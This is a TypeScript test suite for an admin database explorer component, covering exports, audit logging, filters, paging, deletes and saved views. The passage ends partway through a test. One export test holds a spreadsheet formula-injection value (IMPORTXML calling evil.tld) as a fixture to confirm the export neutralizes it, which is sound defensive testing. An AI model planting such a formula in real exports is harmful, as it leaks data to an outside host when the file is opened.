/**
 * @vitest-environment happy-dom
 */
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { MemoryRouter } from 'react-router-dom';
import { ToastProvider } from '@admin/shell/ToastProvider';
import { ResourceExplorer } from './ResourceExplorer';
import {
  fetchResourceCatalog,
  getResource,
  listResource,
  recordResourceExport,
  type ResourceMeta,
  type ResourceRow,
} from './resourceApi';

vi.mock('@admin/shell/console', () => ({
  consoleChrome: { empty: '', metaLabel: '', badge: '' },
}));

vi.mock('@admin/shell/overlays', async (importOriginal) => {
  const actual = await importOriginal<typeof import('@admin/shell/overlays')>();
  return {
    Popover: actual.Popover,
    Sheet: ({
      open,
      onClose,
      headerActions,
      children,
    }: {
      open: boolean;
      onClose: () => void;
      headerActions?: React.ReactNode;
      children: React.ReactNode;
    }) =>
      open ? (
        <div>
          <button tabIndex={0} type="button" onClick={onClose}>
            Close form
          </button>
          {headerActions}
          {children}
        </div>
      ) : null,
    ConfirmDialog: ({
      open,
      title,
      description,
      confirmLabel,
      onConfirm,
    }: {
      open: boolean;
      title: string;
      description: string;
      confirmLabel: string;
      onConfirm: () => void;
    }) =>
      open ? (
        <div role="dialog" aria-label={title}>
          <p data-testid="confirm-description">{description}</p>
          <button tabIndex={0} type="button" onClick={onConfirm}>
            {confirmLabel}
          </button>
        </div>
      ) : null,
  };
});

vi.mock('./DataTable', () => ({
  DataTable: ({
    rows,
    onRowClick,
    onToggleSelect,
    error,
    filtered,
    rowsClickable = true,
  }: {
    rows: ResourceRow[];
    onRowClick: (row: ResourceRow) => void;
    onToggleSelect?: (id: string) => void;
    error: string;
    filtered?: boolean;
    rowsClickable?: boolean;
  }) => (
    <div
      data-testid="data-table"
      data-clickable={String(rowsClickable)}
      data-error={error}
      data-filtered={String(Boolean(filtered))}
    >
      {rows[0] ? (
        <button tabIndex={0} onClick={() => onRowClick(rows[0]!)}>
          Open record
        </button>
      ) : null}
      {rows[0] ? (
        <button tabIndex={0} onClick={() => onToggleSelect?.(String(rows[0]!.id))}>
          Select row
        </button>
      ) : null}
    </div>
  ),
}));

vi.mock('./ResourceForm', () => ({
  ResourceForm: ({
    initial,
    onDirtyChange,
    onRequestDelete,
  }: {
    initial: ResourceRow | null;
    onDirtyChange?: (dirty: boolean) => void;
    onRequestDelete?: () => void;
  }) => (
    <div>
      Heavy field: {String(initial?.heavy_payload ?? 'missing')}
      <button tabIndex={0} type="button" onClick={() => onDirtyChange?.(true)}>
        Change field
      </button>
      {onRequestDelete ? (
        <button tabIndex={0} type="button" onClick={onRequestDelete}>
          Delete record
        </button>
      ) : null}
    </div>
  ),
}));

vi.mock('./resourceApi', async (importOriginal) => {
  const actual = await importOriginal<typeof import('./resourceApi')>();
  return {
    // A pure helper the explorer renders with, so it stays real.
    resourceMutationMode: actual.resourceMutationMode,
    bulkDeleteResource: vi.fn(),
    deleteResource: vi.fn(),
    fetchResourceCatalog: vi.fn(),
    getResource: vi.fn(),
    listResource: vi.fn(),
    recordResourceExport: vi.fn(),
    rowKey: (meta: ResourceMeta, row: ResourceRow) => String(row[meta.pk] ?? ''),
  };
});

const meta: ResourceMeta = {
  name: 'widgets',
  label: 'Widgets',
  group: 'System',
  icon: 'Table2',
  pk: 'id',
  pkType: 'uuid',
  fields: [
    { name: 'id', type: 'uuid', editable: false, required: true },
    { name: 'label', type: 'text', editable: true, required: false },
    { name: 'heavy_payload', type: 'text', editable: true, required: false, heavy: true },
  ],
  searchable: [],
  defaultSort: 'id',
  defaultOrder: 'asc',
  readOnly: false,
  canCreate: true,
  canImport: true,
  canEdit: true,
  canDelete: true,
};

function captureDownloads() {
  const blobs: Blob[] = [];
  const names: string[] = [];
  vi.spyOn(URL, 'createObjectURL').mockImplementation((blob: Blob | MediaSource) => {
    blobs.push(blob as Blob);
    return 'blob:mock';
  });
  vi.spyOn(URL, 'revokeObjectURL').mockImplementation(() => {});
  vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(function (
    this: HTMLAnchorElement,
  ) {
    names.push(this.download);
  });
  return { blobs, names };
}

function renderExplorer(props: { fixedResource?: string } = {}, initialEntry = '/') {
  return render(
    <MemoryRouter initialEntries={[initialEntry]}>
      <ToastProvider>
        <ResourceExplorer {...props} />
      </ToastProvider>
    </MemoryRouter>,
  );
}

beforeEach(() => {
  vi.mocked(fetchResourceCatalog).mockResolvedValue([meta]);
  vi.mocked(listResource).mockResolvedValue({ rows: [{ id: 'widget-1' }], total: 1 });
  vi.mocked(getResource).mockResolvedValue({ id: 'widget-1', heavy_payload: 'loaded' });
  vi.mocked(recordResourceExport).mockResolvedValue(undefined);
});

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
  vi.clearAllMocks();
});

describe('ResourceExplorer page shell and catalog resilience', () => {
  it('shows import only when the server marks the selected resource importable', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    expect(await screen.findByRole('button', { name: 'Import data' })).toBeTruthy();
    cleanup();
    vi.mocked(fetchResourceCatalog).mockResolvedValue([{ ...meta, canImport: false }]);
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByTestId('data-table');
    expect(screen.queryByRole('button', { name: 'Import data' })).toBeNull();
  });

  it('keeps the all-table page identity while describing the selected records panel', async () => {
    vi.mocked(fetchResourceCatalog).mockResolvedValue([
      { ...meta, description: 'User accounts, roles, XP, and billing state.' },
    ]);

    renderExplorer();

    await waitFor(() => expect(screen.getByRole('region', { name: 'Widgets' })).toBeTruthy());
    expect(screen.getByText('Browse every admin-managed table')).toBeTruthy();
    expect(screen.getByRole('heading', { level: 1, name: 'Database' })).toBeTruthy();
    expect(screen.getByRole('region', { name: 'Tables' })).toBeTruthy();
    expect(screen.getByText('User accounts, roles, XP, and billing state.')).toBeTruthy();
  });

  it('does not crash when the API sends searchable: null', async () => {
    vi.mocked(fetchResourceCatalog).mockResolvedValue([
      {
        ...meta,
        // Simulate a nil Go slice encoded as JSON null (pre-normalize backends).
        searchable: null as unknown as string[],
      },
    ]);
    vi.mocked(listResource).mockRejectedValue(new Error('list failed'));

    renderExplorer({ fixedResource: 'widgets' });

    // Search control must render even when searchable arrived as JSON null.
    expect(await screen.findByLabelText('Search widgets')).toBeTruthy();
    expect(screen.queryByText('Admin module error')).toBeNull();
  });
});

describe('ResourceExplorer keyless resources', () => {
  it('keeps the table rendered and rows unclickable when the resource has no primary key', async () => {
    vi.mocked(fetchResourceCatalog).mockResolvedValue([
      // problem_stats ships with an empty pk: its real key is composite.
      { ...meta, name: 'problem_stats', label: 'Problem stats', pk: '', defaultSort: 'problem_id' },
    ]);
    vi.mocked(listResource).mockResolvedValue({ rows: [{ problem_id: 'two-sum' }], total: 1 });

    renderExplorer({ fixedResource: 'problem_stats' });

    const table = await screen.findByTestId('data-table');

    // A composite key gives getResource no single id to fetch, so the rows must
    // not advertise themselves as openable.
    expect(table.getAttribute('data-clickable')).toBe('false');

    // And the keyless notice must never take the fatal-load channel — that state
    // suppresses the whole table, so the operator would lose the list as well.
    expect(table.getAttribute('data-error')).toBe('');
  });

  it('lists a keyless table a deep link names instead of fetching a row it cannot address', async () => {
    vi.mocked(fetchResourceCatalog).mockResolvedValue([
      meta,
      { ...meta, name: 'problem_stats', label: 'Problem stats', pk: '', defaultSort: 'problem_id' },
    ]);
    vi.mocked(listResource).mockResolvedValue({ rows: [{ problem_id: 'two-sum' }], total: 1 });

    renderExplorer({}, '/?resource=problem_stats&open=two-sum');

    expect(
      await screen.findByText(
        'Problem stats has no single-row key, so a link opens its list, not one record.',
      ),
    ).toBeTruthy();
    expect(getResource).not.toHaveBeenCalled();
    expect(listResource).toHaveBeenCalledWith('problem_stats', expect.anything());
    expect(screen.getByTestId('data-table').getAttribute('data-error')).toBe('');
  });

  it('keeps rows clickable when the resource does have a primary key', async () => {
    renderExplorer({ fixedResource: 'widgets' });

    const table = await screen.findByTestId('data-table');
    expect(table.getAttribute('data-clickable')).toBe('true');
  });
});

describe('ResourceExplorer CSV export', () => {
  it('exports the whole result set and neutralizes formula leads', async () => {
    vi.mocked(listResource).mockResolvedValue({
      rows: [{ id: 'widget-1', label: '=IMPORTXML("https://evil.tld/?d="&A2,"//a")' }],
      total: 1,
    });
    const { blobs, names } = captureDownloads();

    renderExplorer({ fixedResource: 'widgets' });

    // Wait for the first page to land: the CSV button is disabled until the
    // query reports a non-zero total.
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'CSV' }));

    await waitFor(() => expect(blobs).toHaveLength(1));
    const csv = await blobs[0]!.text();
    expect(csv.split('\n')[1]).toBe(`widget-1,"'=IMPORTXML(""https://evil.tld/?d=""&A2,""//a"")"`);
    // The export walks the result set at the server's max page width rather than
    // dumping only the rows currently on screen, and says how many it took.
    expect(listResource).toHaveBeenLastCalledWith(
      'widgets',
      expect.objectContaining({ start: 0, end: 200 }),
    );
    expect(names[0]).toBe('widgets-1-rows.csv');
    expect(await screen.findByText('Exported 1 row')).toBeTruthy();
  });

  it('records the export in the audit log before producing the file', async () => {
    const { blobs } = captureDownloads();
    vi.mocked(recordResourceExport).mockImplementation(async () => {
      // The audit row is written first: no file exists yet.
      expect(blobs).toHaveLength(0);
    });

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'JSON' }));

    await waitFor(() => expect(blobs).toHaveLength(1));
    expect(recordResourceExport).toHaveBeenCalledTimes(1);
    expect(recordResourceExport).toHaveBeenCalledWith(
      'widgets',
      expect.objectContaining({ format: 'json', rows: 1, filters: {} }),
    );
  });

  it('makes no file when the audit row cannot be written', async () => {
    vi.mocked(recordResourceExport).mockRejectedValue(new Error('audit failed'));
    const { blobs, names } = captureDownloads();

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'CSV' }));

    await waitFor(() =>
      expect(
        screen
          .getAllByRole('alert')
          .some((el) => el.textContent?.includes('Export not recorded in the audit log')),
      ).toBe(true),
    );
    expect(blobs).toHaveLength(0);
    expect(names).toHaveLength(0);
  });

  it('omits columns the list projection never returns and flags masked ones', async () => {
    vi.mocked(fetchResourceCatalog).mockResolvedValue([
      {
        ...meta,
        fields: [
          ...meta.fields,
          { name: 'token', type: 'text', editable: false, required: false, sensitive: true },
        ],
      },
    ]);
    vi.mocked(listResource).mockResolvedValue({
      rows: [{ id: 'widget-1', label: 'Example', token: '••••••' }],
      total: 1,
    });
    const { blobs } = captureDownloads();

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'CSV' }));

    await waitFor(() => expect(blobs).toHaveLength(1));
    // A header row promising `heavy_payload` sat over an empty cell in every
    // row, because the list endpoint drops heavy columns entirely.
    expect((await blobs[0]!.text()).split('\n')[0]).toBe('id,label,token (masked)');
  });

  it('continues paging until every matching row is exported', async () => {
    vi.mocked(listResource).mockImplementation(async (_name, params = {}) => {
      if (params.end !== 200) return { rows: [{ id: 'widget-screen' }], total: 201 };
      if (params.start === 0) {
        return {
          rows: Array.from({ length: 200 }, (_, index) => ({ id: `widget-${index}` })),
          total: 201,
        };
      }
      return { rows: [{ id: 'widget-200' }], total: 201 };
    });
    const { blobs } = captureDownloads();

    renderExplorer({ fixedResource: 'widgets' });

    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'CSV' }));

    await waitFor(() => expect(blobs).toHaveLength(1));
    expect(listResource).toHaveBeenCalledWith(
      'widgets',
      expect.objectContaining({ start: 200, end: 400 }),
    );
    expect((await blobs[0]!.text()).split('\n')).toHaveLength(202);
  });

  it('reports progress and abandons the walk when the operator cancels', async () => {
    let releaseChunk: (value: { rows: ResourceRow[]; total: number }) => void = () => {};
    vi.mocked(listResource).mockImplementation(async (_name, params = {}) => {
      if (params.end !== 200) return { rows: [{ id: 'widget-screen' }], total: 400 };
      return new Promise((resolve) => {
        releaseChunk = resolve;
      });
    });
    const { blobs } = captureDownloads();

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'CSV' }));

    // A spinner on a disabled button was the only feedback for a walk that can
    // run to hundreds of requests.
    expect(await screen.findByText('Exporting 0 of 400')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'Cancel export' }));

    await waitFor(() => expect(screen.queryByText('Exporting 0 of 400')).toBeNull());
    releaseChunk({ rows: Array.from({ length: 200 }, (_, i) => ({ id: `w-${i}` })), total: 400 });
    await waitFor(() =>
      expect((screen.getByRole('button', { name: 'CSV' }) as HTMLButtonElement).disabled).toBe(
        false,
      ),
    );
    // Cancel means no file and no further paging.
    expect(blobs).toHaveLength(0);
    expect(listResource).not.toHaveBeenCalledWith(
      'widgets',
      expect.objectContaining({ start: 200 }),
    );
  });

  it('asks before walking a result set past the export ceiling', async () => {
    vi.mocked(listResource).mockResolvedValue({ rows: [{ id: 'widget-1' }], total: 210_000 });

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'CSV' }));

    expect(screen.getByRole('dialog', { name: 'Export the first 50,000 rows?' })).toBeTruthy();
    expect(screen.getByTestId('confirm-description').textContent).toBe(
      '210,000 rows match this query',
    );
    expect(listResource).not.toHaveBeenCalledWith('widgets', expect.objectContaining({ end: 200 }));
  });

  it('keeps the row list on screen when an export fails', async () => {
    vi.mocked(listResource).mockImplementation(async (_name, params = {}) => {
      if (params.end === 200) throw new Error('export exploded');
      return { rows: [{ id: 'widget-1' }], total: 1 };
    });

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'CSV' }));

    // The failure is unrelated to the rows on screen, so it may not take the
    // table's fatal-error channel — only the inline strip.
    await waitFor(() => expect(screen.getAllByRole('alert').length).toBeGreaterThan(0));
    expect(screen.getByTestId('data-table').getAttribute('data-error')).toBe('');
    expect(screen.getByRole('button', { name: 'Open record' })).toBeTruthy();

    fireEvent.click(screen.getByRole('button', { name: 'Dismiss error' }));
    await waitFor(() => expect(screen.queryByRole('alert')).toBeNull());
  });
});

describe('ResourceExplorer column filters', () => {
  it('sends an operator filter to the server and drops it when the chip is removed', async () => {
    renderExplorer({ fixedResource: 'widgets' });

    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'Filters' }));
    const filterColumn = screen.getByLabelText('Filter column');
    const filterForm = filterColumn.closest('form') as HTMLFormElement;
    expect(filterForm.style.gridTemplateColumns).toContain('auto-fit');
    expect(filterForm.className).toContain('w-full');
    fireEvent.change(filterColumn, {
      target: { value: 'heavy_payload' },
    });
    fireEvent.change(screen.getByLabelText('Filter operator'), { target: { value: '_like' } });
    fireEvent.change(screen.getByLabelText('Filter value'), { target: { value: 'abc' } });
    fireEvent.click(screen.getByRole('button', { name: 'Add filter' }));

    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.objectContaining({ filters: { heavy_payload_like: 'abc' } }),
      ),
    );
    // The empty state has to know a filter is narrowing the view.
    expect(screen.getByTestId('data-table').getAttribute('data-filtered')).toBe('true');

    fireEvent.click(
      screen.getByRole('button', { name: 'Remove filter heavy_payload contains abc' }),
    );
    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.objectContaining({ filters: {} }),
      ),
    );
  });
});

describe('ResourceExplorer search', () => {
  it('explains a disabled search box instead of looking broken', async () => {
    renderExplorer({ fixedResource: 'widgets' });

    const input = (await screen.findByLabelText('Search widgets')) as HTMLInputElement;
    expect(input.disabled).toBe(true);
    expect(input.title).toBe('This table has no searchable columns');
    expect(input.placeholder).toBe('No searchable columns');
  });

  it('commits the typed query when the operator clicks Refresh', async () => {
    vi.mocked(fetchResourceCatalog).mockResolvedValue([{ ...meta, searchable: ['label'] }]);

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });

    fireEvent.change(screen.getByLabelText('Search widgets'), { target: { value: 'foo' } });
    fireEvent.click(screen.getByRole('button', { name: 'Refresh records' }));

    // Refreshing with the old query while the box reads "foo" is a lie.
    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.objectContaining({ q: 'foo' }),
      ),
    );

    fireEvent.click(screen.getByRole('button', { name: 'Clear search' }));
    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.not.objectContaining({ q: 'foo' }),
      ),
    );
  });
});

describe('ResourceExplorer table switching', () => {
  // The view reset used to run in an effect, after `load` had already fired with
  // the previous table's state — so the first open sent an unsorted request and
  // every switch sent one carrying the old table's search, sort and page.
  it("sends one list request per table, built from that table's own view state", async () => {
    const gadgets: ResourceMeta = {
      ...meta,
      name: 'gadgets',
      label: 'Gadgets',
      defaultSort: 'created_at',
      defaultOrder: 'desc',
    };
    vi.mocked(fetchResourceCatalog).mockResolvedValue([
      { ...meta, searchable: ['label'] },
      gadgets,
    ]);
    vi.mocked(listResource).mockResolvedValue({ rows: [{ id: 'widget-1' }], total: 120 });

    renderExplorer();
    await screen.findByRole('button', { name: 'Open record' });
    expect(listResource).toHaveBeenCalledTimes(1);
    expect(listResource).toHaveBeenLastCalledWith(
      'widgets',
      expect.objectContaining({ sort: 'id', order: 'asc' }),
    );

    // Filter, search, then leave page one (the first two reset the page), so every
    // part of the view has state that could leak into the next table's request.
    fireEvent.click(screen.getByRole('button', { name: 'Filters' }));
    fireEvent.change(screen.getByLabelText('Filter column'), { target: { value: 'label' } });
    fireEvent.change(screen.getByLabelText('Filter value'), { target: { value: 'active' } });
    fireEvent.click(screen.getByRole('button', { name: 'Add filter' }));
    fireEvent.change(screen.getByLabelText('Search widgets'), { target: { value: 'foo' } });
    fireEvent.click(screen.getByRole('button', { name: 'Refresh records' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Next page' }));
    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.objectContaining({ start: 50, q: 'foo', filters: { label: 'active' } }),
      ),
    );

    vi.mocked(listResource).mockClear();
    fireEvent.click(screen.getByRole('button', { name: /Gadgets/ }));
    await waitFor(() => expect(listResource).toHaveBeenCalledWith('gadgets', expect.anything()));

    expect(listResource).toHaveBeenCalledTimes(1);
    expect(listResource).toHaveBeenCalledWith(
      'gadgets',
      expect.objectContaining({ start: 0, sort: 'created_at', order: 'desc', filters: {} }),
    );
    expect(vi.mocked(listResource).mock.calls[0]?.[1]).not.toHaveProperty('q');
  });

  // Command-palette hits, audit rows and the interview workbench all land here
  // through `?resource=&open=`; defaulting to the first table while the catalog
  // resolved sent a list request for a table nobody asked for.
  it('lists only the deep-linked table when a link opens the explorer', async () => {
    const gadgets: ResourceMeta = { ...meta, name: 'gadgets', label: 'Gadgets' };
    vi.mocked(fetchResourceCatalog).mockResolvedValue([meta, gadgets]);
    vi.mocked(getResource).mockResolvedValue({ id: 'gadget-1', heavy_payload: 'loaded' });

    renderExplorer({}, '/?resource=gadgets&open=gadget-1');

    expect(await screen.findByText('Heavy field: loaded')).toBeTruthy();
    expect(getResource).toHaveBeenCalledWith('gadgets', 'gadget-1');
    expect(listResource).toHaveBeenCalledTimes(1);
    expect(listResource).toHaveBeenCalledWith('gadgets', expect.anything());
  });
});

describe('ResourceExplorer paging', () => {
  it('clamps the page when a reload reports fewer rows than the offset', async () => {
    vi.mocked(listResource).mockResolvedValue({ rows: [{ id: 'widget-1' }], total: 60 });

    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'Next page' }));
    await screen.findByText('51–60 of 60');

    // Deleting the tail of the last page leaves the offset past the end.
    vi.mocked(listResource).mockResolvedValue({ rows: [{ id: 'widget-1' }], total: 50 });
    fireEvent.click(screen.getByRole('button', { name: 'Refresh records' }));

    expect(await screen.findByText('1–50 of 50')).toBeTruthy();
  });
});

describe('ResourceExplorer column visibility popover', () => {
  it('closes on Escape and returns focus to its trigger', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });

    const trigger = screen.getByRole('button', { name: 'Choose visible columns' });
    fireEvent.click(trigger);
    expect(screen.getByRole('dialog', { name: 'Visible columns' })).toBeTruthy();

    fireEvent.keyDown(window, { key: 'Escape' });
    await waitFor(() =>
      expect(screen.queryByRole('dialog', { name: 'Visible columns' })).toBeNull(),
    );
    expect(document.activeElement).toBe(trigger);
  });

  it('restores every hidden column in one action', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });

    fireEvent.click(screen.getByRole('button', { name: 'Choose visible columns' }));
    const toggle = screen.getByRole('checkbox', { name: 'label' });
    fireEvent.click(toggle);
    await waitFor(() =>
      expect((screen.getByRole('checkbox', { name: 'label' }) as HTMLInputElement).checked).toBe(
        false,
      ),
    );

    fireEvent.click(screen.getByRole('button', { name: 'Show all' }));
    await waitFor(() =>
      expect((screen.getByRole('checkbox', { name: 'label' }) as HTMLInputElement).checked).toBe(
        true,
      ),
    );
  });
});

describe('ResourceExplorer bulk delete', () => {
  it('states the all-or-nothing caveat where it is not truncated', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'Select row' }));

    expect(screen.getByText(/All-or-nothing: one row blocked by a foreign key/)).toBeTruthy();

    fireEvent.click(screen.getByRole('button', { name: 'Delete selected' }));
    // Dialog descriptions wrap, so the caveat that decides whether the delete
    // lands at all belongs in front of the operator at the moment they confirm —
    // not only on the selection bar behind the modal scrim.
    const description = screen.getByTestId('confirm-description').textContent ?? '';
    expect(description).toContain('1 row from widgets');
    expect(description).toContain('All or nothing');
    expect(description).toContain('cancels the whole delete');
  });
});

describe('ResourceExplorer selection after a refresh', () => {
  it('drops checked rows a refresh no longer returns', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'Select row' }));
    expect(screen.getByText('1 selected')).toBeTruthy();

    // Deleted elsewhere: the refreshed page no longer carries widget-1, so the
    // bulk bar must not keep counting (and sending) it.
    vi.mocked(listResource).mockResolvedValue({ rows: [{ id: 'widget-2' }], total: 1 });
    fireEvent.click(screen.getByRole('button', { name: 'Refresh records' }));

    await waitFor(() => expect(screen.queryByText('1 selected')).toBeNull());
    expect(screen.queryByRole('button', { name: 'Delete selected' })).toBeNull();
  });
});

describe('ResourceExplorer catalog failures', () => {
  it('separates a failed table-catalog fetch from the idle no-selection prompt', async () => {
    vi.mocked(fetchResourceCatalog)
      .mockRejectedValueOnce(new Error('resources 500'))
      .mockResolvedValue([meta]);
    renderExplorer();

    // Styled identically to "Select a table.", an operator read the failure as
    // "nothing selected yet" and kept clicking a list that never populated.
    const failure = (await screen.findAllByText('resources 500'))[0]!;
    expect(failure.closest('[role="alert"]')).toBeTruthy();
    expect(screen.queryByText('Select a table.')).toBeNull();

    fireEvent.click(screen.getAllByRole('button', { name: /Retry/ })[0]!);
    await waitFor(() => expect(fetchResourceCatalog).toHaveBeenCalledTimes(2));
    await waitFor(() => expect(screen.queryByText('resources 500')).toBeNull());
  });
});

describe('ResourceExplorer filters', () => {
  it('does not offer an inert add action before an exact-match value is entered', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });
    fireEvent.click(screen.getByRole('button', { name: 'Filters' }));

    const add = screen.getByRole('button', { name: 'Add filter' }) as HTMLButtonElement;
    fireEvent.change(screen.getByLabelText('Filter column'), { target: { value: 'label' } });
    expect(add.disabled).toBe(true);

    fireEvent.change(screen.getByLabelText('Filter value'), { target: { value: 'active' } });
    expect(add.disabled).toBe(false);
  });
});

describe('ResourceExplorer single-row delete', () => {
  it('names the table and the cascade in the confirm', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    fireEvent.click(await screen.findByRole('button', { name: 'Open record' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Delete record' }));

    const description = screen.getByTestId('confirm-description').textContent ?? '';
    expect(description).toContain('widget-1');
    expect(description).toContain('from widgets');
    expect(description).toContain('cascading foreign key');
  });
});

describe('ResourceExplorer detail loading', () => {
  it('fetches the full record before opening the edit form', async () => {
    renderExplorer({ fixedResource: 'widgets' });

    fireEvent.click(await screen.findByRole('button', { name: 'Open record' }));

    await waitFor(() => expect(getResource).toHaveBeenCalledWith('widgets', 'widget-1'));
    expect(await screen.findByText('Heavy field: loaded')).toBeTruthy();
  });

  it('requires confirmation before dismissing a dirty record form', async () => {
    renderExplorer({ fixedResource: 'widgets' });

    fireEvent.click(await screen.findByRole('button', { name: 'Open record' }));
    expect(await screen.findByText('Heavy field: loaded')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'Change field' }));
    fireEvent.click(screen.getByRole('button', { name: 'Close form' }));

    expect(screen.getByRole('dialog', { name: 'Discard unsaved changes?' })).toBeTruthy();
    expect(screen.getByText('Heavy field: loaded')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: 'Discard changes' }));
    await waitFor(() => expect(screen.queryByText('Heavy field: loaded')).toBeNull());
  });

  it('drops a deep link that names a table this operator cannot browse', async () => {
    renderExplorer({}, '/?resource=not_a_table&open=abc123');

    expect(await screen.findByText('Unknown table “not_a_table”')).toBeTruthy();
    // The id must not stay armed: the next table the operator picks would fetch
    // it against a resource it never belonged to.
    fireEvent.click(screen.getByRole('button', { name: /Widgets/ }));
    await screen.findByRole('button', { name: 'Open record' });
    expect(getResource).not.toHaveBeenCalled();
  });
});

describe('ResourceExplorer saved views', () => {
  beforeEach(() => localStorage.clear());

  async function addLikeFilter(value: string) {
    fireEvent.click(screen.getByRole('button', { name: 'Filters' }));
    fireEvent.change(screen.getByLabelText('Filter column'), {
      target: { value: 'heavy_payload' },
    });
    fireEvent.change(screen.getByLabelText('Filter operator'), { target: { value: '_like' } });
    fireEvent.change(screen.getByLabelText('Filter value'), { target: { value } });
    fireEvent.click(screen.getByRole('button', { name: 'Add filter' }));
    fireEvent.keyDown(window, { key: 'Escape' });
    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.objectContaining({ filters: { heavy_payload_like: value } }),
      ),
    );
  }

  it('saves filters, page size and hidden columns per table and re-applies them', async () => {
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });

    await addLikeFilter('abc');
    fireEvent.change(screen.getByLabelText('Rows per page'), { target: { value: '100' } });
    fireEvent.click(screen.getByRole('button', { name: 'Choose visible columns' }));
    fireEvent.click(screen.getByRole('checkbox', { name: 'label' }));
    fireEvent.keyDown(window, { key: 'Escape' });

    fireEvent.click(screen.getByRole('button', { name: 'Views' }));
    fireEvent.change(screen.getByLabelText('View name'), { target: { value: 'ABC widgets' } });
    fireEvent.click(screen.getByRole('button', { name: 'Save' }));

    const stored = JSON.parse(localStorage.getItem('admin:views:widgets') ?? '[]');
    expect(stored).toHaveLength(1);
    expect(stored[0]).toMatchObject({
      name: 'ABC widgets',
      filters: [{ col: 'heavy_payload', op: '_like', value: 'abc' }],
      pageSize: 100,
      hiddenCols: ['label'],
      sort: 'id',
      order: 'asc',
    });

    // Reset the screen state, then apply the saved view.
    fireEvent.keyDown(window, { key: 'Escape' });
    fireEvent.click(screen.getByRole('button', { name: 'Clear all' }));
    fireEvent.change(screen.getByLabelText('Rows per page'), { target: { value: '50' } });
    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.objectContaining({ filters: {}, end: 50 }),
      ),
    );

    fireEvent.click(screen.getByRole('button', { name: /^Views/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Apply view ABC widgets' }));
    await waitFor(() =>
      expect(listResource).toHaveBeenLastCalledWith(
        'widgets',
        expect.objectContaining({ filters: { heavy_payload_like: 'abc' }, end: 100 }),
      ),
    );
    expect(JSON.parse(localStorage.getItem('admin:cols:widgets') ?? '[]')).toEqual(['label']);
  });

  it('drops a saved filter on a missing column or with an unsupported operator', async () => {
    localStorage.setItem(
      'admin:views:widgets',
      JSON.stringify([
        {
          id: 'v1',
          name: 'Stale',
          q: '',
          filters: [
            { col: 'gone', op: '', value: 'x' },
            { col: 'label', op: '_regex', value: 'x' },
          ],
          sort: 'gone',
          order: 'desc',
          hiddenCols: [],
          pageSize: 999,
          savedAt: '',
        },
      ]),
    );
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });

    fireEvent.click(screen.getByRole('button', { name: /Views/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Apply view Stale' }));
    await waitFor(() => expect(screen.getByText('Applied view “Stale”')).toBeTruthy());
    expect(listResource).toHaveBeenLastCalledWith(
      'widgets',
      expect.objectContaining({ filters: {}, sort: 'id', order: 'asc', end: 50 }),
    );
  });

  it('drops a saved sort on a column that has since become heavy', async () => {
    localStorage.setItem(
      'admin:views:widgets',
      JSON.stringify([
        {
          id: 'v1',
          name: 'By payload',
          q: '',
          filters: [],
          sort: 'heavy_payload',
          order: 'desc',
          hiddenCols: [],
          pageSize: 50,
          savedAt: '',
        },
      ]),
    );
    renderExplorer({ fixedResource: 'widgets' });
    await screen.findByRole('button', { name: 'Open record' });

    fireEvent.click(screen.getByRole('button', { name: /Views/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Apply view By payload' }));
